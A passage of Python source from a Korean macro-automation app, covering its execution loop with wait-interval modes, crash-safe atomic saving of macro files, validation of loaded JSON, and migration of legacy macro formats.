                        if not math.isfinite(gc_loop_count) or gc_loop_count <= 0:
                            self._warn_step(
                                "전체 실행 항목의 반복 횟수가 잘못됐습니다",
                                ValueError(str(raw_count)),
                                once_key=f"global_item_badcount_{raw_count}")
                            continue
                    elif gc_loop_mode == "duration":
                        raw_duration = gc.get("loop_duration", 60.0)
                        try:
                            gc_loop_duration = (
                                float(raw_duration)
                                * unit_to_seconds_multiplier(gc.get("loop_duration_unit", "s")))
                        except (TypeError, ValueError):
                            gc_loop_duration = math.nan
                        if not math.isfinite(gc_loop_duration) or gc_loop_duration <= 0:
                            self._warn_step(
                                "전체 실행 항목의 반복 시간이 잘못됐습니다",
                                ValueError(str(raw_duration)),
                                once_key=f"global_item_badduration_{raw_duration}")
                            continue

                    # Calculate wait time
                    interval_mode = gc.get("interval_mode", "fixed")
                    unit_multiplier = unit_to_seconds_multiplier(gc.get("interval_unit", "s"))
                    wait_time = 0.0
                    try:
                        if interval_mode == "fixed":
                            wait_time = float(gc.get("interval", 0.0)) * unit_multiplier
                        elif interval_mode == "random":
                            min_unit_mult = unit_to_seconds_multiplier(gc.get("interval_min_unit", "s"))
                            max_unit_mult = unit_to_seconds_multiplier(gc.get("interval_max_unit", "s"))
                            wait_time = random.uniform(
                                float(gc.get("interval_min", 0.0)) * min_unit_mult,
                                float(gc.get("interval_max", 0.0)) * max_unit_mult
                            )
                        elif interval_mode == "sequence":
                            seq_type = gc.get("sequence_type", "arithmetic")
                            if seq_type not in ("arithmetic", "geometric", "custom"):
                                raise ValueError(f"알 수 없는 수열 방식: {seq_type}")
                            seq_start = float(gc.get("seq_start", 0.0)) * unit_multiplier
                            # 등비의 공비는 배율이라 단위를 곱하지 않는다(_calculate_action_wait_time과 같이).
                            seq_step = float(gc.get("seq_step", 0.0))
                            if seq_type == "arithmetic":
                                seq_step *= unit_multiplier
                            run_idx = current_state["run_count"]

                            if seq_type == "arithmetic":
                                wait_time = seq_start + (run_idx * seq_step)
                            elif seq_type == "geometric":
                                wait_time = seq_start * (seq_step ** run_idx)
                            else:
                                seq_custom_str = gc.get("seq_custom", "")
                                custom_vals = [
                                    float(x.strip()) * unit_multiplier
                                    for x in seq_custom_str.split(',') if x.strip()
                                ]
                                if custom_vals:
                                    # Use last value if run_idx exceeds array length
                                    idx_to_use = min(run_idx, len(custom_vals) - 1)
                                    wait_time = custom_vals[idx_to_use]
                                else:
                                    wait_time = seq_start
                        elif interval_mode == "expr":
                            # 전체 실행의 사이클 항목도 단계 설정 창에서 fx 대기를 고를 수 있다.
                            # 저장된 수식과 전용 단위를 공용 계산기에 넘기지 않으면 이 모드만
                            # wait_time=0인 채로 남아, 설정했는데도 사이클 사이를 전혀 쉬지 않는다.
                            wait_time = float(self._calculate_action_wait_time(
                                gc, current_state["run_count"]))
                        else:
                            raise ValueError(f"알 수 없는 대기 방식: {interval_mode}")
                    except (AttributeError, TypeError, ValueError, OverflowError) as exc:
                        self._warn_step(
                            "전체 실행 항목의 대기 설정이 잘못됐습니다",
                            exc,
                            once_key=f"global_item_badinterval_{seq_idx}")
                        continue

                    if not math.isfinite(wait_time):
                        self._warn_step(
                            "전체 실행 항목의 대기 설정이 잘못됐습니다",
                            ValueError(str(wait_time)),
                            once_key=f"global_item_badinterval_{seq_idx}")
                        continue

                    if wait_time < 0: wait_time = 0.0

                    gc_start_time = self._now()
                    gc_run_count = item_runs_done
                    self._dry_run_last_round = ""     # 앞 줄의 '2/3회차'가 다음 줄의 질문에 남지 않게

                    while self.is_running:
                        self._check_global_duration()
                        if gc_loop_mode == "duration" and self._now() - gc_start_time >= gc_loop_duration:
                            break
                        if gc_loop_mode == "count" and gc_run_count >= gc_loop_count:
                            break
                        if gc_loop_mode == "once" and gc_run_count >= 1:
                            break
                        if self.dry_run:
                            self._dry_run_round_marker(
                                ("sequence", seq_idx),
                                f"전체 실행: {self.cycles[c_idx].get('name') or f'사이클 {c_idx + 1}'}",
                                gc_loop_mode, gc_run_count, gc_loop_count)

                        if self._stop_frame is None:
                            self._stop_frame = {"mode": self.cycles[c_idx].get("loop_mode", "once"), "row": 0,
                                                "total": None, "step": None, "step_name": ""}
                        self._stop_frame_ready = True
                        self._execute_cycle_logic(c_idx)
                        if not self.is_running:
                            break       # 멈춘 회차의 변수 조작까지 하면, 이어 할 때 한 번 더 한다
                        # 이어서 시작한 자리는 이 회차에서만 쓴다 - 목록이 비어 건너뛰면 남아 다음 회차의 앞 행을 빼먹었다.
                        self._resume_cycle_run = self._start_action_a_idx = self._start_action_cycle_index = None
                        self._apply_var_edit(gc)
                        with self._stop_point_lock:      # 이 회차는 끝났다 - 뒤의 대기에서 멈추면 다음 회차부터
                            self._stop_item_runs = gc_run_count + 1
                            self._stop_frame = None
                        after_all = after_loop_wait_seconds(gc)
                        # 뒤에 오래 기다리면 지금 남긴다 - 1초 제한에 걸려 대기 내내 '처리 중'이면, 그때 앱이 꺼졌을 때 끝낸 회차를 또 한다.
                        self._checkpoint_progress(force=max(wait_time, after_all) >= self.CHECKPOINT_MIN_SECONDS)

                        # Dry-run skips real inter-cycle waiting entirely (rehearsal verifies order/
                        # branching quickly, not real timing) - see _dry_run_simulate_action.
                        if wait_time > 0 and self.dry_run:
                            self._dry_run_note_waits_skipped()
                            self._emit_dry_run("log", f"⏱ 사이클 '{self.cycles[c_idx].get('name', '')}' 뒤에 {wait_time:g}초 대기")
                        if wait_time > 0 and not self.dry_run:
                            # Use the trigger-aware sleep so background monitors (e.g. a "click potion
                            # when HP is low" watcher) get a chance to fire even if this cycle has no
                            # actions of its own, or the actions never call _sleep_with_check.
                            self._sleep_with_check(wait_time, False)

                        gc_run_count += 1

                    # 되풀이가 다 끝난 뒤 한 번 기다리기(after_loop_wait) - 바퀴마다 쉬는 실행 후 대기와 따로다.
                    after_all = after_loop_wait_seconds(gc)
                    if after_all > 0 and self.is_running:
                        if self.dry_run:
                            self._dry_run_note_waits_skipped()
                            self._emit_dry_run("log", f"⏱ 사이클 '{self.cycles[c_idx].get('name', '')}' 반복이 다 끝난 뒤 {after_all:g}초 대기")
                        else:
                            self._sleep_with_check(after_all, False)

                current_state["run_count"] += 1

                # 한 바퀴가 사실상 즉시 끝났다면(= 이번 패스가 아무 일도 하지 않았다면) 잠깐 쉰다.
                # 실제 대기는 전부 위 for 루프 "안"에 있기 때문에, 시퀀스가 비었거나·백그라운드
                # 트리거만 있거나(그건 감시 스레드가 따로 돌린다)·배치된 사이클이 전부 비어 있으면
                # 이 while이 sleep 없이 한 코어를 100% 태우며 돈다. 게다가 일시중지 게이트도
                # _check_global_duration(= for 루프 안)에만 걸려 있어 그 상태에선 Pause조차 안 먹혔다.
                # _sleep_with_check를 쓰면 쉬는 동안 일시중지·트리거 검사도 같이 살아난다.
                # 실제로 일을 한 패스는 이 분기에 걸리지 않으므로 정상 실행 속도에는 영향이 없다.
                if time.perf_counter() - pass_start_mono < 0.01:
                    self._sleep_with_check(0.05, False)

            except RestartException:
                # 재시작은 "처음부터 다시"이므로, 아직 못 쓴 재개 건너뛰기가 남아있었다면
                # 여기서 완전히 버린다 - 방금 새로 초기화한 시퀀스에 이전 인덱스를 적용하면 안 된다.
                resume_pass_active = False
                self._resume_cycle_run = self._start_action_a_idx = None
                self.state_stack.clear()
                current_state = self._new_global_execution_state()
                if current_state is None:
                    self.is_running = False
                    break
                continue
            except ChangeOrderException as e:
                # 마찬가지로 임시(재배열된) 시퀀스는 원래 인덱스 체계와 다르므로 건너뛰기를 끈다.
                resume_pass_active = False
                self._resume_cycle_run = self._start_action_a_idx = None
                self.state_stack.append(current_state.copy())
                # Generate temporary cycles_to_run from string
                temp_cycles = []
                order_parts = [x.strip() for x in e.new_order.split('-') if x.strip()]
                for part in order_parts:
                    try:
                        idx = int(part) - 1
                        if idx >= 0:
                            temp_cycles.append({
                                "cycle_index": idx,
                                "interval_mode": "fixed",
                                "interval": 0.0,
                                "loop_mode": "once",
                                "loop_count": 1
                            })
                    except:
                        pass

                current_state = {
                    "cycles_to_run": temp_cycles,
                    "run_count": 0,
                    "start_time": self._now(),
                    "loop_mode": e.loop_mode,
                    "loop_val": e.loop_val,
                    "is_temp": True
                }
                continue
            except MacroTriggerException:
                break
            except Exception as e:
                self.is_running = False
                if self.update_status:
                    if "FailSafeException" in type(e).__name__:
                        self._failsafe_stop()
                    else:
                        # 사용자에게는 읽을 수 있는 문장을, 원문 예외와 스택은 콘솔로 분리한다.
                        # 예전엔 "Error: list index out of range" 같은 파이썬 예외 원문이 그대로
                        # 상태줄에 떴다 - 사용자가 보고 할 수 있는 게 아무것도 없는 메시지다.
                        # (_log_and_notify를 쓰지 않는 이유: 그 함수도 update_status를 부르는데
                        #  바로 아래에서 덮어써버려서 두 번 쓰는 셈이 된다.)
                        import traceback as _tb
                        print(f"[Ornel] 실행 중 오류로 매크로가 정지됨: {type(e).__name__}: {e}")
                        _tb.print_exc()
                        self.update_status(
                            f"오류가 발생해 정지했습니다 ({type(e).__name__}). 어느 액션에서 정지했는지는 홈 화면의 실패 요약에 있습니다.")
                        # 사용자에게는 읽을 수 있는 요약을, 파이썬 예외 원문은 '상세'에만 둔다.
                        self._record_failure(
                            "action_error",
                            "액션을 실행하는 중 오류가 나서 매크로가 정지했습니다.",
                            detail={"내부 오류": f"{type(e).__name__}: {e}",
                                    "기술 정보": _tb.format_exc(limit=6)},
                            outcome="매크로 정지")
                break

    def macro_data_dict(self):
        """저장 파일에 들어가는 것과 정확히 같은 딕셔너리. save_to_file과 자동 저장, 그리고
        "저장 안 한 변경이 있는지"를 판별하는 지문 계산이 모두 이걸 공유해야 셋이 어긋나지 않는다."""
        data = self._macro_data_base()
        # 입력 선언은 **있을 때만** 싣는다 - 입력이 없는 매크로의 파일 모양·지문은 예전과 같다.
        if self.inputs:
            data["inputs"] = self.inputs
        per_pc = [name for name in (getattr(self, "per_pc_variables", None) or []) if name in self.variables]
        if per_pc:
            data["per_pc_variables"] = sorted(dict.fromkeys(per_pc))
        if getattr(self, "saved_with", ""):
            data["app_versions"] = {"created": self.created_with or self.saved_with, "saved": self.saved_with}
        return data

    def _macro_data_base(self):
        return {
            "schema_version": SCHEMA_VERSION,
            "actions": self.actions,
            "action_order": self.action_order,
            "cycles": self.cycles,
            "conditions": self.conditions,
            "global_monitors": self.global_monitors,
            "global_cycle_order": self.global_cycle_order,
            "global_cycles": self.global_cycles,
            "global_sequence": self.global_sequence,
            "global_loop_mode": self.global_loop_mode,
            "global_loop_count": self.global_loop_count,
            "global_loop_duration": self.global_loop_duration,
            "global_loop_duration_unit": self.global_loop_duration_unit,
            "hide_overlay": self.hide_overlay,
            "use_antiban": self.use_antiban,
            "stop_on_user_input": self.stop_on_user_input,
            "takeover_pause": getattr(self, "takeover_pause", False),
            "yield_to_others": getattr(self, "yield_to_others", False),
            "skip_run_options_prompt": self.skip_run_options_prompt,
            "run_overrides": self.current_run_overrides(),
            "variables": self._variables_for_persistence(),
            "variable_initial": self.variable_initial,
            "current_cycle_idx": self.current_cycle_idx,
        }

    def macro_fingerprint(self):
        """지금 매크로 내용의 지문. 편집 지점마다 dirty 플래그를 세우는 대신 내용 자체를
        비교한다 - 엔드포인트를 하나라도 빠뜨리면 조용히 틀리는 방식을 피하기 위해서다."""
        import json as _json, hashlib as _hashlib
        try:
            return self._fingerprint_of(self.macro_data_dict())
        except Exception:
            return None   # 지문을 못 만들면 "모름"이고, is_dirty가 보수적으로 True를 준다

    @staticmethod
    def _fingerprint_of(macro_data):
        """매크로 데이터의 지문. 기본값을 따르는 실행 중 동작 칸은 빼고 센다 - 모든 매크로 기본값을 바꿨다고 열린 매크로가
        '저장 안 됨'이 되지 않게. 저장(save_to_file)도 이것을 쓴다 - 두 곳이 다르게 세면 저장 직후에도 '저장 안 됨'이 된다."""
        import json as _json, hashlib as _hashlib
        data = dict(macro_data)
        for key in RUN_BEHAVIOR_KEYS:
            if key not in (data.get("run_overrides") or {}):
                data.pop(key, None)
        blob = _json.dumps(data, sort_keys=True, ensure_ascii=False, default=str)
        return _hashlib.sha1(blob.encode("utf-8", "replace")).hexdigest()

    def mark_saved(self):
        """지금 내용을 "저장된 상태"로 확정한다. 저장/불러오기 직후에 부른다."""
        self._saved_fingerprint = self.macro_fingerprint()

    def is_dirty(self):
        """마지막 저장/불러오기 이후 내용이 바뀌었는지. 판단이 불가능하면 안전하게 True."""
        current = self.macro_fingerprint()
        saved = getattr(self, "_saved_fingerprint", None)
        if current is None or saved is None:
            return True
        return current != saved

    def save_to_file(self, filepath):
        """Save current cycles and conditions to a JSON file."""
        import json as _json
        import os as _os
        import copy as _copy
        import hashlib as _hashlib
        _os.makedirs(_os.path.dirname(filepath), exist_ok=True)
        # 📰 저장한 앱 판을 적는다(4차 점검 F2) - 다음 판에서 바뀐 규칙을 이 매크로에 알릴지 가른다.
        try:
            import build_info as _build_info
            self.saved_with = str(getattr(_build_info, "APP_VERSION", "") or "")
            if not getattr(self, "created_with", ""):
                self.created_with = self.saved_with
        except Exception:
            pass
        data = _copy.deepcopy(self.macro_data_dict())
        saved_fingerprint = self._fingerprint_of(data)
        # 목적지 파일에 바로 쓰면 안 된다. 'w'는 여는 순간 기존 내용을 비우므로, 쓰는 도중
        # 디스크가 가득 차거나 앱이 종료되면 **이미 저장돼 있던 매크로가 통째로 사라진다**
        # (반쪽짜리 JSON만 남아 다시 열리지 않는다). 이미지가 들어간 매크로는 수십 MB라
        # 쓰는 데 시간이 걸려 그 사이에 끼일 여지도 크다.
        # 옆에 임시 파일로 다 쓴 뒤 한 번에 갈아끼운다 - 자동 저장이 쓰는 방식과 같다
        # (backend/server.py의 _atomic_write_json).
        #
        # **flush + fsync가 반드시 필요하다.** 갈아끼우기(os.replace)만으로는 "옛것 아니면
        # 새것"까지만 보장된다. 내용이 아직 OS 캐시에 있는 채로 이름 바꾸기가 먼저 디스크에
        # 닿으면, 갑자기 전원이 나갔을 때 **이름은 새 파일인데 속은 빈** 상태가 남는다.
        # 그러면 원본도 없고 새것도 없다. 이미지가 든 매크로는 수십 MB라 쓰는 시간이 길어
        # 그 틈이 실제로 벌어진다.
        #
        # 임시 이름도 mkstemp로 받는다. filepath + ".tmp"로 고정하면 같은 파일을 동시에
        # 저장할 때 서로의 임시 파일을 밟는다.
        import tempfile as _tempfile
        directory = _os.path.dirname(_os.path.abspath(filepath))
        fd, tmp = _tempfile.mkstemp(
            prefix=f".{_os.path.basename(filepath)}.", suffix=".tmp", dir=directory)
        try:
            with _os.fdopen(fd, 'w', encoding='utf-8') as f:
                fd = -1                      # 여기서부터는 fdopen이 소유한다
                # 개정 번호는 파일에만 적는다 - 지문(macro_data_dict)에 넣으면 저장 직후에도 '바뀜'이 된다.
                _json.dump(dict(data, format_revision=FORMAT_REVISION), f, ensure_ascii=False, indent=2, default=str)
                f.flush()
                _os.fsync(f.fileno())
            with open(tmp, "rb") as written:
                digest = _hashlib.sha256(written.read()).hexdigest()
            window_utils.retry_locked(_os.replace, tmp, filepath)
        except BaseException:
            # 실패했으면 원본은 손대지 않은 채 그대로 두고, 쓰다 만 임시 파일만 치운다.
            if fd >= 0:
                try:
                    _os.close(fd)
                except OSError:
                    pass
            try:
                _os.remove(tmp)
            except OSError:
                pass
            raise
        self._saved_fingerprint = saved_fingerprint
        return digest, data.get("actions", {})

    @staticmethod
    def _validate_loaded_macro_shape(data):
        """Reject JSON that cannot be a macro before migration touches live engine state."""
        if isinstance(data, list):
            if not data:
                raise ValueError("매크로 파일에는 사이클이 하나 이상 있어야 합니다.")
            for cycle in data:
                if not isinstance(cycle, dict):
                    raise ValueError("이전 형식 매크로의 사이클 항목은 객체여야 합니다.")
                if "actions" in cycle and not isinstance(cycle["actions"], list):
                    raise ValueError("이전 형식 사이클의 actions 항목은 목록이어야 합니다.")
                if not all(isinstance(action, dict) for action in cycle.get("actions", [])):
                    raise ValueError("이전 형식 사이클의 actions 항목은 객체 목록이어야 합니다.")
            return
        if not isinstance(data, dict):
            raise ValueError("매크로 파일의 최상위 값은 객체 또는 이전 형식 목록이어야 합니다.")
        if "cycles" not in data:
            raise ValueError("매크로 파일에 cycles 항목이 없습니다.")

        expected_types = {
            "actions": dict,
            "action_order": list,
            "cycles": list,
            "conditions": list,
            "global_monitors": list,
            "global_cycles": list,
            "global_sequence": list,
            "variables": dict,
            "variable_initial": dict,
        }
        for key, expected in expected_types.items():
            if key in data and not isinstance(data[key], expected):
                raise ValueError(f"매크로 파일의 {key} 항목 형식이 올바르지 않습니다.")
        if not data["cycles"]:
            raise ValueError("매크로 파일에는 사이클이 하나 이상 있어야 합니다.")

        if not all(isinstance(action, dict) for action in data.get("actions", {}).values()):
            raise ValueError("매크로 파일의 액션 항목은 객체여야 합니다.")
        names = [("액션 이름표", key, UNSAFE_NAME_CHARS_RE) for key in data.get("actions", {})]
        names += [("액션 이름표", action.get("id"), UNSAFE_NAME_CHARS_RE) for action in data.get("actions", {}).values()
                  if isinstance(action.get("id"), str)]
        for what, name, unsafe in names:
            if unsafe.search(str(name)):
                raise ValueError(f"매크로 파일의 {what}에 사용할 수 없는 텍스트(< > \" ' ` \\ 또는 제어 문자)가 있습니다: "
                                 f"{str(name)[:40]!r} - 다른 사람이 만든 파일이면 열지 마세요.")
        for cycle in data["cycles"]:
            if not isinstance(cycle, dict):
                raise ValueError("매크로 파일의 사이클 항목은 객체여야 합니다.")
            for key in ("actions", "action_ids"):
                if key in cycle and not isinstance(cycle[key], list):
                    raise ValueError(f"사이클의 {key} 항목은 목록이어야 합니다.")
            if not all(isinstance(step, dict) for step in cycle.get("actions", [])):
                raise ValueError("사이클의 actions 항목은 객체 목록이어야 합니다.")
        for key in ("conditions", "global_monitors", "global_cycles", "global_sequence"):
            if not all(isinstance(item, dict) for item in data.get(key, [])):
                raise ValueError(f"매크로 파일의 {key} 항목은 객체 목록이어야 합니다.")

    def apply_run_behavior(self, data):
        """매크로 데이터의 실행 중 동작을 엔진에 넣는다 - 이 매크로만 칸은 그 값, 나머지는 지금 기본값."""
        self.run_overrides = run_overrides_from(data)
        self.follow_run_defaults()

    def follow_run_defaults(self):
        """이 매크로만이 아닌 칸을 지금 모든 매크로 기본값으로 맞춘다(기본값을 바꾼 뒤에도 부른다)."""
        defaults = run_defaults()
        overrides = getattr(self, "run_overrides", None) or {}
        for key in RUN_BEHAVIOR_KEYS:
            setattr(self, key, bool(overrides[key]) if key in overrides else defaults[key])

    def current_run_overrides(self):
        """이 매크로만 칸 - 따로 표시한 칸에 더해, 값을 직접 바꿔 기본값과 달라진 칸도 넣는다(시험·옛 코드가 값만 바꿔도 안 사라지게)."""
        defaults = run_defaults()
        marked = getattr(self, "run_overrides", None) or {}
        out = {}
        for key in RUN_BEHAVIOR_KEYS:
            value = bool(getattr(self, key, defaults[key]))
            if key in marked or value != defaults[key]:
                out[key] = value
        return out

    def set_run_override(self, key, value):
        """이 매크로만 다르게 한다."""
        if key not in RUN_BEHAVIOR_KEYS:
            raise KeyError(key)
        self.run_overrides = {**self.current_run_overrides(), key: bool(value)}
        setattr(self, key, bool(value))

    def clear_run_override(self, key):
        """이 매크로만을 풀고 기본값을 따르게 한다."""
        overrides = self.current_run_overrides()
        overrides.pop(key, None)
        self.run_overrides = overrides
        self.follow_run_defaults()

    def run_overrides_after_edit(self, data):
        """글 형식(.ams)처럼 여섯 값을 통째로 다시 주는 고치기에서, 바뀌지 않은 '따름' 칸은 계속 따르게 한다."""
        overrides = self.current_run_overrides()
        for key in RUN_BEHAVIOR_KEYS:
            if not isinstance(data, dict) or data.get(key) is None:
                continue
            value = bool(data[key])
            if key in overrides or value != bool(getattr(self, key, RUN_BEHAVIOR_FACTORY[key])):
                overrides[key] = value
        return overrides

    def _restore_macro_data(self, data):
        """Restore only persisted macro fields after a failed transactional load."""
        self.actions = data["actions"]
        self.action_order = data["action_order"]
        self.cycles = data["cycles"]
        self.conditions = data["conditions"]
        self.global_monitors = data["global_monitors"]
        self.global_cycle_order = data["global_cycle_order"]
        self.global_cycles = data["global_cycles"]
        self.global_sequence = data["global_sequence"]
        self.global_loop_mode = data["global_loop_mode"]
        self.global_loop_count = data["global_loop_count"]
        self.global_loop_duration = data["global_loop_duration"]
        self.global_loop_duration_unit = data["global_loop_duration_unit"]
        self.apply_run_behavior(data)   # 실행 중 동작 여섯 칸(이 매크로만 + 기본값)
        self.variables = data["variables"]
        self.variable_initial = data["variable_initial"]
        self.per_pc_variables = list(data.get("per_pc_variables") or [])
        self.inputs = data.get("inputs", [])
        self.current_cycle_idx = data["current_cycle_idx"]

    def _coords_from_file(self, act, raw):
        """저장 파일에서 읽은 coords를 tuple 목록으로. **목록이 아니면 안 터진다.**

        JSON은 tuple을 모르므로 저장할 때 목록이 된다 - 그걸 되돌리는 자리다. 그런데
        손으로 고친 파일이나 AI가 쓴 매크로에는 숫자나 글자가 들어 있을 수 있고,
        그때 예전에는 `'int' object is not iterable`이 그대로 사용자에게 나갔다.
        이 함수의 다른 거절은 전부 한국어로 이유를 말하는데 여기만 그랬다.

        빈 목록으로 두면 실행할 때 좌표를 쓰는 액션이 알아서 걸러낸다
        (_normalized_action_coords) - 여기서 매크로 전체를 못 열게 만들 일은 아니다."""
        if isinstance(raw, (list, tuple)):
            return [tuple(c) if isinstance(c, list) else c for c in raw]
        self._log_and_notify(
            f"'{action_display_name(act)}'의 좌표를 읽을 수 없어 비워 둡니다",
            ValueError(bad_value_note(raw)),
            once_key="load_bad_coords:%s" % (act.get("id") or act.get("name") or "?"))
        return []

    def _unknown_saved_fields(self, data):
        """불러온 .json에서 **이 버전이 모르는 칸 이름**들. 형식 번호(schema_version)는 칸을 더할 때 올리지 않아
        왔다 - 새 앱이 저장한 파일을 옛 앱이 열면 번호가 같아 경고 없이 열리고, 다시 저장하면 새 설정(예: 📌 고정한
        판단)이 말없이 사라졌다. 번호 대신 칸 이름을 직접 본다. 맨 위 칸은 저장할 때 쓰는 칸과 아는 칸 목록으로,
        액션·사이클·스텝·조건·실행 흐름 항목은 **바로 아래 칸 이름만** 본다(변수 이름처럼 사용자가 지은 이름은 보지 않는다)."""
        try:
            from script_known_fields import KNOWN_FIELDS
        except ImportError:
            return []
        known = set(KNOWN_FIELDS) | {"format_revision"}
        try:
            known |= set(self._macro_data_base())
        except Exception:
            pass
        found = []

        def look(item):
            if isinstance(item, dict):
                found.extend(key for key in item if isinstance(key, str) and key not in known)

        look(data)
        for action in (data.get("actions") or {}).values() if isinstance(data.get("actions"), dict) else ():
            look(action)
        for cycle in data.get("cycles") or []:
            look(cycle)
            for step in (cycle.get("actions") or []) if isinstance(cycle, dict) else []:
                look(step)
        for key in ("conditions", "global_sequence", "global_monitors", "inputs"):
            for item in data.get(key) or []:
                look(item)
        return list(dict.fromkeys(found))

    def load_from_file(self, filepath):
        """Load atomically: a malformed file must not partially replace the current macro."""
        import copy as _copy
        previous_data = _copy.deepcopy(self.macro_data_dict())
        previous_schema_version = getattr(self, "loaded_schema_version", SCHEMA_VERSION)
        previous_saved_fingerprint = getattr(self, "_saved_fingerprint", None)
        try:
            return self._load_from_file_unchecked(filepath)
        except BaseException:
            self._restore_macro_data(previous_data)
            self.loaded_schema_version = previous_schema_version
            self._saved_fingerprint = previous_saved_fingerprint
            self.invalidate_action_name_cache()
            raise

    def _load_from_file_unchecked(self, filepath):
        """Load cycles and conditions from a JSON file."""
        import json as _json
        import os as _os
        import uuid as _uuid
        if _os.path.exists(filepath):
            import hashlib
            with open(filepath, "rb") as f:
                raw = f.read()
            data = _json.loads(raw.decode("utf-8-sig"))
            self._loaded_file_digest = hashlib.sha256(raw).hexdigest()
            self._validate_loaded_macro_shape(data)
            if isinstance(data, dict):
                # 이 필드가 없으면 도입 이전에 저장된 파일이다(0세대). 아래 마이그레이션들은
                # 여전히 필드 유무로 동작하므로 세대와 무관하게 그대로 둔다 - 지금 이 값은
                # "앞으로 판단할 근거"와 "미래 파일 경고"를 위해 기록해 두는 것이다.
                raw_schema = data.get("schema_version", 0)
                try:
                    self.loaded_schema_version = int(raw_schema)
                except (TypeError, ValueError):
                    # **숫자가 아니면 비교에서 파이썬 원문 오류가 샌다.** 이 함수의 다른
                    # 거절은 전부 한국어로 이유를 말하는데 여기만
                    # "'>' not supported between instances of 'str' and 'int'"이 나갔다.
                    # 형식 번호를 모르면 "아주 옛날 파일"로 보는 것이 가장 덜 위험하다 -
                    # 미래 파일 경고를 안 띄울 뿐, 읽는 방식은 필드 유무로 정해진다.
                    self._log_and_notify(
                        f"매크로 파일의 형식 번호를 읽을 수 없어 이전 형식으로 처리합니다",
                        ValueError(bad_value_note(raw_schema)),
                        once_key="load_bad_schema")
                    self.loaded_schema_version = 0
                if self.loaded_schema_version > SCHEMA_VERSION and self.update_status:
                    # 새 버전에서 저장한 파일을 옛 앱으로 여는 경우. 모르는 필드는 조용히
                    # 무시되는데, 그걸 모른 채 다시 저장하면 그 설정들이 사라진다.
                    self.update_status(
                        f"이 파일은 더 새로운 버전(형식 {self.loaded_schema_version})에서 저장됐습니다. "
                        f"모르는 설정은 무시되며, 이대로 저장하면 사라집니다.")
                elif self.update_status and _int_or_zero(data.get("format_revision")) > FORMAT_REVISION:
                    # 형식 번호는 같지만 **칸이 더 많은** 앱이 저장했다. 칸 이름은 판단에 쓰지 않고(아는 칸 목록이
                    # 모든 칸을 다 담았다고 장담할 수 없다 - 거짓 경보가 난다) 안내에만 보탠다.
                    unknown = self._unknown_saved_fields(data)
                    shown = (" (" + ", ".join(unknown[:5]) + (f" 외 {len(unknown) - 5}개" if len(unknown) > 5 else "")
                             + ")") if unknown else ""
                    self.update_status(
                        f"⚠️ 이 파일은 더 새로운 RUNNIVE에서 저장됐습니다{shown}. 이 버전이 모르는 설정은 실행에 사용되지 "
                        f"않고, 이대로 저장하면 사라질 수 있습니다. RUNNIVE를 업데이트한 뒤 여세요.")

                self.actions = data.get("actions", {})
                self.action_order = data.get("action_order", [])
                self.cycles = data["cycles"]
                self.conditions = data.get("conditions", [])
                self.global_monitors = data.get("global_monitors", [])
                self.global_cycle_order = data.get("global_cycle_order", "1")
                self.global_cycles = data.get("global_cycles", [])
                self.global_sequence = data.get("global_sequence", [])
                self.global_loop_mode = data.get("global_loop_mode", "infinite")
                self.global_loop_count = data.get("global_loop_count", 1)
                self.global_loop_duration = data.get("global_loop_duration", 60.0)
                self.global_loop_duration_unit = data.get("global_loop_duration_unit", "s")
                # 실행 중 동작 여섯 칸: run_overrides(이 매크로만) + 모든 매크로 기본값. 옛 파일은 처음 값과 다른 칸만 이 매크로만.
                self.apply_run_behavior(data)
                self.variables = data.get("variables", {})
                self.variable_initial = data.get("variable_initial", {})
                self.per_pc_variables = [str(n) for n in (data.get("per_pc_variables") or []) if isinstance(n, str)]
                versions = data.get("app_versions") if isinstance(data.get("app_versions"), dict) else {}
                self.created_with = str(versions.get("created") or "")
                self.saved_with = str(versions.get("saved") or "")
                # 입력 선언은 규칙(workflow_inputs)에 맞아야 싣는다. 어긋나면 불러오기 전체를 되돌린다.
                self.inputs = workflow_inputs.normalize_declarations(data.get("inputs"))
                self.current_cycle_idx = data.get("current_cycle_idx", 0)

                # **옛 형식의 백그라운드 감시는 실행되지 않는다 - 그 사실을 말해 준다.**
                # 지금은 반사 동작을 "실행 순서 안의 watch 항목"으로 둔다(화면도 .ams도
                # 그렇게 만든다). 실행할 때 감시 목록은 그 항목들에서만 뽑으므로
                # (_background_monitors_for_runtime), global_monitors에만 적힌 감시는
                # 파일에 멀쩡히 남아 있는 채로 **한 번도 안 돈다**. "물약 아이콘이 보이면
                # 물약 먹기" 같은 반사 동작이 조용히 사라진 채로 매크로가 도는 것이다.
                #
                # 자동으로 실행 순서에 합치지는 않는다. 옛 파일이 같은 감시를 양쪽에 적어
                # 두었다면 **두 번 발동**하게 되는데, 물약을 두 번 먹거나 주문을 두 번
                # 넣는 쪽이 안 도는 것보다 나쁘다. 대신 무엇이 안 도는지 알려주고
                # 사용자가 전체 실행 관리에서 다시 넣게 한다.
                감시된조건 = {
                    item.get("condition_index") for item in self.global_sequence
                    if isinstance(item, dict) and item.get("is_background")}
                안도는감시 = [m for m in self.global_monitors
                          if isinstance(m, dict)
                          and m.get("cond_index") not in 감시된조건]
                if 안도는감시 and self.update_status:
                    이름들 = ", ".join(dict.fromkeys(
                        str(m.get("name") or self._condition_name_at(m.get("cond_index")))
                        for m in 안도는감시[:3]))
                    self.update_status(
                        f"⚠️ 이 파일의 백그라운드 감시 {len(안도는감시)}개는 예전 형식이라 "
                        f"실행되지 않습니다({이름들}) — 왼쪽 '세부 편집'의 전체 실행 관리에서 "
                        f"'백그라운드 대기'로 다시 추가해 주세요.")

                # Migration logic for global_cycles
                #
                # **실행 순서를 아예 모르던 옛 파일에만 한다.** 예전에는 목록이 비어 있기만
                # 하면 돌아서, 실행 순서를 화면에서 하나씩 다 빼고 저장한 매크로를 다시 열면
                # **지운 사이클이 되살아났다**(실측). 새 파일은 순서 글자를 안 쓰는데도
                # 기본값 "1"이 그대로 남아 있어서, 그 "1"이 사이클 하나를 만들어 냈다.
                #
                # 비어 있음과 없음은 다르다. 새 파일은 비어 있어도 global_sequence 칸을
                # 반드시 적는다(macro_data_dict). 그 칸이 아예 없는 파일만 옛 파일이다.
                # 실행 순서를 통째로 지우는 길이 순서 글자까지 비우고 있었던 것은
                # (backend/server.py의 "전체 삭제") 바로 이 되살아남을 막으려던 것인데,
                # 한 길에만 있어서 하나씩 빼는 길로는 그대로 새어 나갔다.
                옛파일 = "global_sequence" not in data
                if 옛파일 and not self.global_cycles and self.global_cycle_order:
                    order_parts = [x.strip() for x in self.global_cycle_order.split('-') if x.strip()]
                    for part in order_parts:
                        try:
                            idx = int(part) - 1
                            if idx >= 0:
                                self.global_cycles.append({
